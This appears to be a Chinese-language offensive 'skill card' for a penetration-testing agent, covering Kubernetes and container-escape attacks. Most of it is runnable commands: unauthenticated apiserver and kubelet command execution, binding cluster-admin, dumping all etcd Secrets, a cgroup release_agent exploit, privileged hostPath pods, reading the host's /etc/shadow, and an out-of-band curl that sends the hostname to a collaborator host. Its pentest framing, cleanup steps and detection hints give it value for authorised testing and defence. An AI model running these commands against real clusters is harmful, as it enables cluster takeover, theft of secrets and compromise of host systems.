---
name: k8s-container-escape
aliases: ["6443直接能连", "kubelet10250能执行命令", "容器里怎么逃到宿主机", "etcd能扒到所有secret", "api返回了pod清单"]
description: >-
  K8s 集群面与容器内提权逃逸时用。触发：6443/10250/10255/2379/8080 暴露，`/version` 回 JSON，
  `/api/v1/namespaces` 无 token 回 200，`/pods` 回 Pod 清单，或已拿到 ServiceAccount Token / 已在容器内。
  产出：apiserver 未授权、kubelet 命令执行、etcd 全量 Secrets、容器逃逸到宿主的判据。
group: nonweb
chain_stage: ③ 边界突破·云原生面
absorbed:
  - cloud-k8s / offensive-k8s-attacks / kubelet-anon-pod-surface / k8s-network-recon
  - k8s-container-escape 的 Phase 1 环境识别与攻击决策树
  - 容器逃逸判据（CapEff / hostPath / docker.sock / cgroup release_agent）
version: 1.0.0
---

# K8s 与容器逃逸（apiserver / kubelet / etcd / 逃逸判据）

## 一、触发信号
- 端口面：6443（apiserver）、10250（kubelet TLS）、10255（kubelet 只读）、2379/2380（etcd）、8080（apiserver insecure，老集群）、30000-32767（NodePort）。
- HTTP 面：`/version` 回 `{"major":"1","minor":...}`；`/api/v1/namespaces`、`/api/v1/pods`、`/healthz`、`/metrics` 无凭据可达。
- 容器内信号：`/.dockerenv` 存在、`/run/secrets/kubernetes.io/serviceaccount/token` 可读、`hostname` 形如 `<deploy>-<rs>-<hash>-<rand>`、`env | grep -i kube` 有 `KUBERNETES_SERVICE_HOST`。
- 编排痕迹：`/proc/1/cgroup` 含 `kubepods|docker|containerd|kubepods.slice`。
- 主机侧线索：`kubelet` 默认 10250 只认客户端证书，但很多交付把 `--anonymous-auth=true` 留着。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 跨层成立：容器内能读宿主文件（`/host/etc/shadow`）/ `nsenter` 后 `hostname` 为节点名 / 从 apiserver 起了特权 Pod 并 exec 到宿主 | 三项齐：入口、跨层证据、宿主侧可见结果 |
| `unverified` | 拿到 SA token、kubelet `/pods` 清单、或 etcd 只读到 keys，但没跨层 | 有数据面，无宿主面 |
| `hint` | 只探到端口与 `/version`，或 `can-i` 显示零权限 | 记"K8s 面存在" |
| `false-positive` | 6443 连 `/version` 都 401（强制双向 TLS）、10250 回 404 被当"命令执行可用"、NodePort 上是普通业务端口 | 无一个可用接口即不进成果 |

硬门槛：**「能读 Pod 清单」不是逃逸，能读宿主文件或能起特权 Pod 才是**。报告里必须写清"从哪一层到哪一层"。
## 三、命令
### 3.1 apiserver 未授权（6443 / 8080）
```bash
curl -sk https://<TARGET>:6443/version | head -c 200
curl -sk -o /dev/null -w 'anon pods: %{http_code}\n' https://<TARGET>:6443/api/v1/namespaces/default/pods
curl -sk https://<TARGET>:6443/api/v1/namespaces | head -c 300
curl -sk https://<TARGET>:6443/apis | head -c 200            # 有哪些 API 组
curl -s  -o /dev/null -w 'insecure 8080: %{http_code}\n' http://<TARGET>:8080/api/v1/pods
# 拿到 SA token（多数 Pod 自带）
SA=/var/run/secrets/kubernetes.io/serviceaccount/token
curl -sk -H "Authorization: Bearer $(cat $SA)" https://<TARGET>:6443/api/v1/pods | jq -r '.items[].metadata.name'
# 权限自检（判"能干什么"，别瞎试）
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" auth can-i --list
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" get secrets -A
```
判据：`can-i --list` 出现 `create pods`、`create pods/exec`、`get secrets`、`impersonate` 任一，就是可升级点。`create clusterrolebinding` 直接给当前身份绑 `cluster-admin`：
```bash
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" \
  create clusterrolebinding own --clusterrole=cluster-admin --serviceaccount=default:default
```
### 3.2 kubelet 10250：命令执行（KubeletCs 的 `/run` 与 `/exec`）
```bash
curl -sk https://<TARGET>:10250/pods | head -c 400            # 匿名可读时直接给全部容器清单
curl -sk https://<TARGET>:10250/metrics | head -5
curl -s  http://<TARGET>:10255/pods | head -c 400             # 老版本只读口
# 从 /pods 里挑一个：namespace / pod 名 / container 名
curl -sk https://<TARGET>:10250/pods | jq -r '.items[] | "\(.metadata.namespace) \(.metadata.name) \(.spec.containers[0].name)"'
# 执行（POST，body 里给 cmd；回显通常是纯文本）
curl -sk -X POST "https://<TARGET>:10250/run/<NS>/<POD>/<CONTAINER>" -d 'cmd=id'
curl -sk -X POST "https://<TARGET>:10250/run/<NS>/<POD>/<CONTAINER>" -d 'cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token'
curl -sk -X POST "https://<TARGET>:10250/run/<NS>/<POD>/<CONTAINER>" -d 'cmd=curl -s http://<COLLAB>/k?h=$(hostname)'   # 无回显时的带外确认
# /exec 走 websocket，websocat 更省事
websocat --insecure -H "X-Stream-Protocol-Version: v4.channel.k8s.io" \
  "wss://<TARGET>:10250/exec/<NS>/<POD>/<CONTAINER>?command=sh&command=-c&command=id&stdout=1&stderr=1"
```
判据：`/run` 回体就是命令 stdout（`uid=0(root)` 一类）；`/pods` 回 JSON 且 `.items` 非空。403 只说明匿名被拒，转 §3.1 拿 token 再来。
### 3.3 etcd 2379：全量 Secrets（最值钱的一步）
```bash
export ETCDCTL_API=3
# 无认证 etcd（很多自建集群裸奔）
etcdctl --endpoints=http://<TARGET>:2379 get / --prefix --keys-only | head -40
etcdctl --endpoints=http://<TARGET>:2379 get /registry/secrets --prefix --keys-only | head -40
etcdctl --endpoints=http://<TARGET>:2379 get /registry/secrets/default/<NAME> | strings | head -40
# 有证书时（从 kubelet 或 master 上捡 ca.crt/etcd 证书）
etcdctl --endpoints=https://<TARGET>:2379 --cacert=ca.crt --cert=etcd.crt --key=etcd.key \
  get /registry/secrets --prefix --keys-only
# 快照一把梭（能拍快照就等于把集群数据库拖走）
etcdctl --endpoints=https://<TARGET>:2379 --cacert=ca.crt --cert=etcd.crt --key=etcd.key \
  snapshot save /tmp/etcd.db && ls -lh /tmp/etcd.db
```
判据：keys 列表里出现 `/registry/secrets/`，取出的值 `strings` 后含 `token:`、`ca.crt`、`password` 片段 → Secrets 全量可读。
### 3.4 容器内：先判自己在哪一层，再谈逃逸
```bash
cat /proc/1/cgroup | head -3
ls -la /.dockerenv /run/secrets/kubernetes.io 2>/dev/null
grep -E 'CapEff|CapPrm' /proc/self/status          # 000001ffffffffff = 全 capability（特权容器）
mount | grep -Ei 'hostpath|/host|docker.sock|containerd.sock'
ls -l /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
hostname; cat /etc/hostname
```
逃逸五条路（按命中概率排序，哪条成立走哪条）：
```bash
# ① 特权容器 / CAP_SYS_ADMIN：挂宿主根
mkdir -p /mnt/h && mount /dev/sda1 /mnt/h 2>/dev/null || mount -o bind / /mnt/h
ls /mnt/h/etc/shadow && head -1 /mnt/h/etc/shadow
# ② hostPID=true：直接 nsenter 进宿主 1 号进程
nsenter -t 1 -m -u -i -n -p -- /bin/sh -c 'hostname; id; ls /root'
# ③ 挂了 docker.sock / containerd.sock：起一个挂宿主根的容器
docker -H unix:///var/run/docker.sock run --rm -v /:/host alpine chroot /host sh -c 'id; cat /etc/shadow'
# ④ cgroup v1 release_agent（需 CAP_SYS_ADMIN）
mkdir /tmp/cg && mount -t cgroup -o rdma cgroup /tmp/cg && mkdir /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
echo "/bin/sh -c 'id > /tmp/pwned'" > /tmp/cg/release_agent
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"
# ⑤ 宿主目录可写（hostPath 挂进来的 /etc/kubernetes/manifests）→ 落静态 Pod
ls -ld /etc/kubernetes/manifests /var/lib/kubelet 2>/dev/null
```
判据（这一条决定算不算 `confirmed`）：`/mnt/h/etc/shadow` 首行是宿主 `root:`；或 `nsenter` 后 `hostname` 等于节点名（不是 Pod 名）；或 `docker ps` 能列出本 Pod 之外的容器。任一条成立即跨层，仅"有特权标志"不算。
### 3.5 从 NodePort / Service 网段继续铺
```bash
# 集群内 DNS 与服务发现（Pod 里直接可用）
getent hosts kubernetes.default.svc.cluster.local
for s in $(cat /etc/resolv.conf | awk '/nameserver/{print $2}'); do dig +short -x $s; done
# NodePort 段扫（从容器内或宿主侧都行）
nmap -Pn -p30000-32767 --open -T4 <NODE_IP>
# 有 create pods 权限时起特权 Pod 一步到位
kubectl --server=https://<TARGET>:6443 --insecure-skip-tls-verify --token="$(cat $SA)" run pwn \
  --image=alpine --restart=Never --overrides='{"spec":{"hostPID":true,"hostNetwork":true,
  "containers":[{"name":"pwn","image":"alpine","command":["/bin/sh","-c","sleep 100000"],
  "securityContext":{"privileged":true},"volumeMounts":[{"name":"h","mountPath":"/host"}]}],
  "volumes":[{"name":"h","hostPath":{"path":"/"}}]}}'
```

### 补充：Phase 1 环境识别（SA token / CA / namespace 一次取全）

```bash
# ① 确认在容器内
cat /proc/1/cgroup 2>/dev/null | grep -qi 'docker\|kubepods\|containerd' && echo in-container
ls /.dockerenv 2>/dev/null || ls /run/secrets/kubernetes.io 2>/dev/null
hostname            # Pod 名通常含 deployment 名
env | grep -i kube

# ② K8s 环境信息（几乎每个 Pod 都有 SA token）
SA_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
CA_CERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null)
echo "$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT"

# ③ 用 token 打本命名空间 pods（集群内地址，不需要 6443 外网可达）
curl -sk -H "Authorization: Bearer $SA_TOKEN" \
  "https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT/api/v1/namespaces/$NAMESPACE/pods"

# ④ 外部端口面速查：6443 apiserver / 10250 kubelet / 10255 kubelet 只读 / 2379 etcd / 8080 apiserver insecure
```

### 补充：Phase 2 攻击决策树（先判位置，再选面，别按端口顺序试）

```text
当前位置？
├─ 容器内部
│   ├─ 特权容器（privileged=true / CapEff 含 SYS_ADMIN）→ 挂宿主盘 → 逃逸
│   ├─ 挂了 hostPath / docker.sock / containerd.sock     → 逃逸
│   ├─ 有 SA Token → SelfSubjectRulesReview / can-i → 按 RBAC 权限打
│   ├─ 能 create pods / pods/exec / impersonate → 起特权 Pod 或进高权 Pod
│   └─ 普通容器 → cgroup release_agent / 内核漏洞 / 静态 Pod
├─ 可访问 kubelet(10250)  → 未授权即任意 Pod 命令执行（/pods + /run）
├─ 可访问 apiserver(6443/8080)
│   ├─ 匿名 200 → 直接创建特权 Pod
│   └─ 有 token → can-i 列权限 → RBAC 面
└─ 可访问 etcd(2379)     → 全量 Secrets / 快照
```

判据顺序固定：**先拿「我能做什么」（can-i）→ 再挑动作**，不要先起 Pod 后找权限。

### 补充：Phase 3 容器逃逸速查（特权容器与 docker.sock）

```bash
# 特权判定：CapEff 全能力（不同内核位数不同，关键是含 SYS_ADMIN / bit21）
cat /proc/1/status | grep -i cap
grep -E 'CapEff|CapPrm' /proc/self/status

# ① 挂宿主文件系统（设备名按 lsblk / fdisk -l 实测，别硬写 sda1）
mkdir -p /tmp/hostroot
lsblk 2>/dev/null || fdisk -l 2>/dev/null
mount /dev/sda1 /tmp/hostroot && chroot /tmp/hostroot bash
# 或宿主根已被 hostPath 挂进来
ls /host/etc/shadow 2>/dev/null && head -1 /host/etc/shadow

# ② Docker Socket（存在即可起特权容器挂宿主）
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | head -c 300
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/create?name=x \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["/bin/sh","-c","id; cat /etc/shadow"],"Binds":["/:/host"]}'
```

判据：`chroot` 进的 `/etc/shadow` 首行是宿主 `root:`；或 `containers/json` 能列出本 Pod 之外的容器。

### 补充：Phase 4 Kubelet 未授权细节（`/pods` 与 `/run` 分开判）

```bash
# 清单（匿名可读时直接给全部容器，含 namespace/pod/container 名）
curl -sk https://<TARGET>:10250/pods | jq -r '.items[] | "\(.metadata.namespace) \(.metadata.name) \(.spec.containers[0].name)"'
# 只读老口
curl -s http://<TARGET>:10255/pods | head -c 300
# 命令执行（POST，`cmd` 参数；回显是纯文本）
curl -sk -X POST https://<TARGET>:10250/run/<NS>/<POD>/<CONTAINER> -d 'cmd=id'
```

`/pods` 与 `/run` 的鉴权分支不同：`/pods` 回 403 不代表 `/run` 不可用，两条各单发一次再下结论。

### 补充：Phase 5 集群接管（SelfSubjectAccessReview 与自评权限）

```bash
# 用 SA token 自评「能不能 create pods」（比 can-i 更适合只有 curl 的环境）
curl -sk -H "Authorization: Bearer $SA_TOKEN" -H 'Content-Type: application/json' \
  "https://<TARGET>:6443/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview",
       "spec":{"resourceAttributes":{"verb":"create","resource":"pods"}}}'
# 换资源再问一遍：pods/exec、secrets、nodes/proxy、impersonate
curl -sk -H "Authorization: Bearer $SA_TOKEN" -H 'Content-Type: application/json' \
  "https://<TARGET>:6443/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
```

判据：`allowed:true` 且随后真能起特权 Pod 并 exec 到宿主，才算集群接管；只有 `allowed:true` 是 `hint`。

### 补充：工具速查

| 工具 | 用途 |
|---|---|
| `kubectl` | 集群管理、`auth can-i`、起 Pod / exec |
| `kubeletctl` | kubelet 10250 的 `/pods`、`/run`、`/exec` 一把梭 |
| `CDK` | 容器逃逸自动化（无依赖单文件，容器内直接跑） |
| `PEIRATES` | K8s 渗透框架（枚举 + 逃逸 + 权限提升链） |
| `etcdctl` | etcd 读取与 `snapshot save` |
| `websocat` | `/exec` 的 websocket 通道 |

### 补充：offensive-container-escape 的可执行细节

**两条 30 秒判「是不是特权」的活探针**（比读 CapEff 更直接）：

```bash
ip link add dummy0 type dummy 2>/dev/null && echo "PRIV (NET_ADMIN)" && ip link del dummy0
mount -t tmpfs none /tmp/test 2>/dev/null && echo "PRIV (SYS_ADMIN)" && umount /tmp/test
```

**能力解码与危险位**：

```bash
cat /proc/1/status | grep CapEff            # 例 0000003fffffffff
capsh --decode=0000003fffffffff             # 解成名字清单
cat /proc/self/status | grep -E 'CapEff|CapPrm'; capsh --print
```

看位不看整数值：`CAP_SYS_ADMIN`（挂载/cgroup/命名空间）、`CAP_SYS_PTRACE`（跨命名空间注入）、`CAP_NET_ADMIN`（抓包/ARP）、`CAP_DAC_OVERRIDE`、`CAP_SYS_RAWIO`（`/dev/mem`）、`CAP_SYS_MODULE`、`CAP_MKNOD`。

**隔离检查（哪一层破了就从哪层走）**

```bash
ls -la /proc/1/ns/ | awk '{print $NF}'      # 与 /proc/self/ns/ 的 inode 相同 = 共享该命名空间
cat /proc/1/mountinfo | grep -E '/dev/sd|/dev/nvme|hostPath'; findmnt
cat /proc/1/root/etc/shadow                 # hostPID 共享时可直接读宿主根
ps aux | head -20                           # 看到宿主的 systemd/kubelet = PID 命名空间共享
```

**CAP_SYS_PTRACE 的跨层注入**：共享 PID 命名空间后 `ptrace(PTRACE_ATTACH, 1, 0, 0)` 附到宿主 1 号进程，再 POKETEXT 写代码；等价轻量做法是先读 `/proc/1/root/` 拿宿主文件。

**CAP_DAC_READ_SEARCH → shocker（`open_by_handle_at`）**：容器内用挂载点 fd 暴力枚举 inode handle 打开宿主 `/etc/shadow`，绕开路径与权限检查；只在有这个能力且内核未修时成立。

**cgroup 逃逸先判版本**：`stat -fc %T /sys/fs/cgroup/` → `cgroup2fs` = v2（**没有 release_agent**，这条路直接死）；`tmpfs` = v1。v1 一行版：

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* 2>/dev/null | head -n1)); mkdir -p $d/w; echo 1 > $d/w/notify_on_release
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab); echo "$t/c" > $d/release_agent
printf '#!/bin/sh\nid>/o\n' > /c; chmod +x /c; sh -c "echo 0 > $d/w/cgroup.procs"; sleep 1; cat /o
```

**containerd 侧（docker.sock 之外的第二条路）**

```bash
ctr -a /run/containerd/containerd.sock containers list
ctr -a /run/containerd/containerd.sock run --privileged --net-host \
  --mount type=bind,src=/,dst=/mnt/host,options=rbind docker.io/library/alpine:latest esc /bin/sh
```

**运行时 CVE 面（先打版本号）**：`runc --version`；CVE-2019-5736（runc <1.0.0-rc6，覆写 `/proc/self/exe`）、CVE-2024-21626 Leaky Vessels（runc ≤1.1.11，`WORKDIR /proc/self/fd/8` 拿到宿主 fd）、CVE-2020-15257（containerd-shim + hostNetwork）。内核侧：DirtyPipe CVE-2022-0847（5.8–5.16.10，**容器内改宿主 `/etc/passwd` 因为 page cache 共享**）、CVE-2023-32233 nftables（<6.4）、CVE-2021-3493 overlayfs（Ubuntu）、CVE-2016-5195 DirtyCow。

**沙箱面**：`cat /proc/1/status | grep Seccomp`（0 关 / 1 严 / 2 filter）、`cat /proc/1/attr/current`（`unconfined` = 无 AppArmor）；两者都松且有 `CAP_SYS_MODULE` 时可 `insmod` 自编模块。

**自动化工具**：`./cdk evaluate`（零依赖单文件，先在容器里跑这个）、`./amicontained`（打印 runtime/capabilities）、`deepce.sh`（有出网时拉取）。

**写报告时给检测侧留一条**：Falco 规则「容器内写 `notify_on_release`」= CRITICAL 告警；同理 `--privileged`、`hostPID`、挂 `/var/run/docker.sock` 都是审计项——你走哪条，报告里就点明对应的检测点缺失。

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| SA token + `get secrets` | 拖全部 Secrets（含镜像仓库凭据、云 AK/SK） | 本卡 §3.1 → `cloud-iam-privesc` |
| kubelet `/run` 执行 | 在 Pod 语境拿 env，找云元数据 | `cloud-metadata-harvesting` 等价打法、`cloud-iam-privesc` |
| 逃逸到宿主 | 宿主当跳板打控制面与其它节点 | `host-post-exploit`、`tunnel-c2` |
| etcd 快照 | 离线解出全量对象与证书 | 本卡 §3.3 |
| 镜像仓库凭据 | 拉私有镜像找源码与密钥 | `source-leak-git-env` |
| 集群内网段 | 打同网段的数据库与中间件 | `internal-pivot-scan` |
## 五、常见假阴性（这几条最容易判成"打不动"）
1. **6443 只探 `/` 回 404 就收工**：apiserver 的 `/` 恒 404，必须探 `/version`、`/healthz`、`/api/v1/namespaces`。
2. **10250 回 403 判"没洞"**：403 是匿名被拒，但 `/pods` 与 `/run` 的鉴权是分开的；先 `curl -sk https://T:10250/pods`，再换 token 重试，别一次定生死。
3. **`can-i --list` 为空就放弃**：默认 SA 往往只有 `selfsubjectrulesreviews`，但同 Pod 里其它容器、`/var/run/secrets/.../token` 的其它挂载点（如 `/etc/pki/token`）可能有更高权限的 token。
4. **`CapEff` 不是 `1ffffffffff` 就判"非特权"**：`CAP_SYS_ADMIN`（bit 21）单独存在也能挂 cgroup 与宿主盘，看位不看整数值。
5. **`nsenter -t 1` 报 `Operation not permitted` 就判"逃不了"**：那是 `hostPID=false`。转 hostPath / docker.sock / 静态 Pod 三条路，别用一条路否掉全部。
6. **etcd 连上但 `get /` 空**：v3 必须 `--prefix`，且路径前缀是 `/registry/`；没加 prefix 只返回那个精确 key。
7. **`curl --unix-socket docker.sock` 通不了就判"没有 sock"**：socket 文件在但当前进程不在 docker 组 / 无访问权限（`ls -la` 看属组与 mode）；`/run/containerd/containerd.sock` 常是第二条路。
8. **特权容器里 `mount /dev/sda1` 失败就判"逃不了"**：容器内设备名常常不是 `sda1`，`lsblk`/`fdisk -l` 看真实设备；或者宿主根早已被 `hostPath` 挂在 `/host`。
9. **SelfSubjectAccessReview 回 `allowed:false` 就判死**：它只回答「这个动词 + 这个资源」，换 `pods/exec`、`secrets`、`nodes/proxy`、`impersonate` 再问，常有一条为 true。
10. **只探 `/pods` 不看 `/run`（或反过来）**：两者鉴权分支不同，一个 403 另一个可用；两条各单发一次再判。
## 六、清理与留痕
- 清对象：删掉自己建的 Pod / Deployment / clusterrolebinding（`kubectl delete clusterrolebinding own`），删掉 `/tmp/cg`、`/tmp/pwned`、`/mnt/h` 挂载点。
- 恢复挂载：`umount /mnt/h`、`umount /tmp/cg`，`rmdir` 空目录；确认 `/etc/kubernetes/manifests` 下没有自己写的 yaml。
- 处置 token：本次用过的 SA token 视为已泄露，在报告里点名（`namespace:sa`），便于客户轮转。
- 留痕四件套：入口（端口+接口）、跨层判据（`/host/etc/shadow` 首行或 `nsenter` 后的 `hostname`）、宿主侧可见结果、用到的 token 来源路径。落 `runs/k8s-<host>.md`。
## 七、与相邻卡分工
本卡负责"从集群外或容器内跨到宿主"这一段，并对 apiserver/kubelet/etcd 三个面给出唯一判据。逃逸到宿主之后的翻文件、找凭据、提权交 `host-post-exploit`；从 Pod 里拿到云元数据或 AK/SK 之后的枚举提权交 `cloud-iam-privesc`；集群内网段铺面交 `internal-pivot-scan`，隧道交 `tunnel-c2`；镜像里的源码与密钥交 `source-leak-git-env`。
